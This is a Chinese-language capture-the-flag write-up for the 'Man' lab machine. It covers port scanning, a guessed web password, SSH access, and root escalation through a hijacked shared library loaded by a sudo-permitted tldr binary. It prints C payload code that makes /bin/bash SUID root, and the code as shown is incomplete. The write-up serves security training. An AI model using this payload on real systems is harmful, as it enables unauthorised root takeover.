---
date: 2025-11-14T21:46:52+08:00
title : 'MazeSec-Man'
categories:
  - Target Machine
tags:
  - mazesec
---

```text
$ nmap -sVC -O -p 22,80 192.168.31.108 -oN nmapscan/nmap_tcp
Starting Nmap 7.95 ( https://nmap.org ) at 2025-11-14 08:48 EST
Nmap scan report for Man (192.168.31.108)
Host is up (0.00040s latency).

PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 8.4p1 Debian 5+deb11u3 (protocol 2.0)
| ssh-hostkey:
|   3072 f6:a3:b6:78:c4:62:af:44:bb:1a:a0:0c:08:6b:98:f7 (RSA)
|   256 bb:e8:a2:31:d4:05:a9:c9:31:ff:62:f6:32:84:21:9d (ECDSA)
|_  256 3b:ae:34:64:4f:a5:75:b9:4a:b9:81:f9:89:76:99:eb (ED25519)
80/tcp open  http    Apache httpd 2.4.62 ((Debian))
|_http-title: VIP\xE5\x95\x86\xE5\xBA\x97 - \xE6\x94\xAF\xE4\xBB\x98\xE6\xBC\x8F\xE6\xB4\x9E\xE5\xAE\x9E\xE9\xAA\x8C\xE5\xAE\xA4
| http-cookie-flags:
|   /:
|     PHPSESSID:
|_      httponly flag not set
|_http-server-header: Apache/2.4.62 (Debian)
MAC Address: 08:00:27:B3:49:F0 (PCS Systemtechnik/Oracle VirtualBox virtual NIC)
Warning: OSScan results may be unreliable because we could not find at least 1 open and 1 closed port
Device type: general purpose|router
Running: Linux 4.X|5.X, MikroTik RouterOS 7.X
OS CPE: cpe:/o:linux:linux_kernel:4 cpe:/o:linux:linux_kernel:5 cpe:/o:mikrotik:routeros:7 cpe:/o:linux:linux_kernel:5.6.3
OS details: Linux 4.15 - 5.19, OpenWrt 21.02 (Linux 5.4), MikroTik RouterOS 7.2 - 7.5 (Linux 5.6.3)
Network Distance: 1 hop
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

OS and Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 7.92 seconds


$ gobuster dir -u http://192.168.31.108/ -w /usr/share/wordlists/seclists/Discovery/Web-Content/directory-list-2.3-medium.txt -x php,txt,html,zip -q
/index.php            (Status: 200) [Size: 470]
/login.php            (Status: 200) [Size: 433]
/register.php         (Status: 200) [Size: 421]
/cart.php             (Status: 302) [Size: 0] [--> login.php]
/database             (Status: 301) [Size: 319] [--> http://192.168.31.108/database/]
/logout.php           (Status: 302) [Size: 0] [--> index.php]
/config.php           (Status: 200) [Size: 0]
/checkout.php         (Status: 302) [Size: 0] [--> index.php]
/payment.php          (Status: 200) [Size: 2045]
/functions.php        (Status: 200) [Size: 0]
```

有很多页面，基本上就是一个支付系统，可以买 vip

database 里面是数据库，真实的，实时更新，填写的工单和新建的用户都能在里面看到

![截图 1](assets/001.png)

![截图 2](assets/002.png)

然后我还猜出了 ll104567 用户的密码，是 ll104567，因为我设置密码的时候也是用的 tom:tom ...

![截图 3](assets/003.png)

![截图 4](assets/004.png)

查看个人信息

![截图 5](assets/005.png)

```text
xingchen:5ttlFRhy9SzudMqnlStG

$ ssh xingchen@192.168.31.108

xingchen@Man:~$ cat user.txt
flag{user-fe3a1495532761cbdf5153a058cf7101}

xingchen@Man:/tmp$ sudo -l
Matching Defaults entries for xingchen on Man:
    env_reset, mail_badpass, secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin

User xingchen may run the following commands on Man:
    (ALL) NOPASSWD: /usr/bin/tldr

xingchen@Man:/tmp$ readlink -f /usr/bin/tldr
/usr/bin/tldr-hs
```

这个命令写的漂亮 我收藏了 学习一下

原理很简单，就是一个 .so 共享库的劫持

```text
xingchen@Man:~$ ldd /usr/bin/tldr-hs | grep '=>' | awk '{print $3}' | xargs ls -lah
-rw-rw-rw- 1 root root 287K Jun 16  2020 /lib/x86_64-linux-gnu/libcmark.so.0.29.0
lrwxrwxrwx 1 root root   12 Aug 15  2024 /lib/x86_64-linux-gnu/libc.so.6 -> libc-2.31.so
lrwxrwxrwx 1 root root   13 Aug 15  2024 /lib/x86_64-linux-gnu/libdl.so.2 -> libdl-2.31.so
lrwxrwxrwx 1 root root   15 Feb 20  2021 /lib/x86_64-linux-gnu/libffi.so.7 -> libffi.so.7.1.0
lrwxrwxrwx 1 root root   16 Nov 23  2021 /lib/x86_64-linux-gnu/libgmp.so.10 -> libgmp.so.10.3.2
lrwxrwxrwx 1 root root   12 Aug 15  2024 /lib/x86_64-linux-gnu/libm.so.6 -> libm-2.31.so
lrwxrwxrwx 1 root root   18 Aug 15  2024 /lib/x86_64-linux-gnu/libpthread.so.0 -> libpthread-2.31.so
lrwxrwxrwx 1 root root   13 Aug 15  2024 /lib/x86_64-linux-gnu/librt.so.1 -> librt-2.31.so
lrwxrwxrwx 1 root root   15 Aug 15  2024 /lib/x86_64-linux-gnu/libutil.so.1 -> libutil-2.31.so

$ cat vuln_helper/exp_so.c
// gcc -shared -fPIC -o exp.so exp_so.c -ldl
#include <stdio.h>
#include <stdlib.h>
#include <sys/types.h>
#include <unistd.h>
#include <string.h>

__attribute__((constructor)) void init() {
    if (geteuid() == 0) {
        system("chmod u+s /bin/bash 2>/dev/null");
        system("echo 'SUID set by exp.so' > /tmp/exp_success 2>/dev/null");
    }
}

void set_suid() __attribute__((visibility("default")));
void set_suid() {
    if (geteuid() == 0) {
        system("chmod u+s /bin/bash 2>/dev/null");
        system("chmod 4755 /bin/bash 2>/dev/null");
    }

$ scp vuln_helper/exp_so.c xingchen@192.168.31.108:/tmp

xingchen@Man:/tmp$ gcc -shared -fPIC -o exp.so exp_so.c -ldl

xingchen@Man:/tmp$ sudo /usr/bin/tldr ls
/usr/bin/tldr: symbol lookup error: /usr/bin/tldr: undefined symbol: cmark_parse_document
xingchen@Man:/tmp$ ls -al /bin/bash
-rwsr-xr-x 1 root root 1168776 Apr 18  2019 /bin/bash


xingchen@Man:/tmp$ bash -p
bash-5.0# id
uid=1000(xingchen) gid=1000(xingchen) euid=0(root) groups=1000(xingchen)

bash-5.0# cd /root
bash-5.0# ls -la
total 44
drwx------  6 root root 4096 Nov 12 07:38 .
drwxr-xr-x 18 root root 4096 Mar 18  2025 ..
lrwxrwxrwx  1 root root    9 Mar 18  2025 .bash_history -> /dev/null
-rw-r--r--  1 root root  570 Jan 31  2010 .bashrc
drwxr-xr-x  4 root root 4096 Apr  4  2025 .cache
drwx------  3 root root 4096 Apr  4  2025 .gnupg
drwxr-xr-x  3 root root 4096 Mar 18  2025 .local
-rw-r--r--  1 root root  148 Aug 17  2015 .profile
-rw-r--r--  1 root root   44 Nov 12 06:59 root.txt
drw-------  2 root root 4096 Apr  4  2025 .ssh
-rw-------  1 root root 7026 Nov 12 07:38 .viminfo
bash-5.0# cat root.txt
flag{root-89aba1bd3cf78870653787ec0e0abf7a}
```
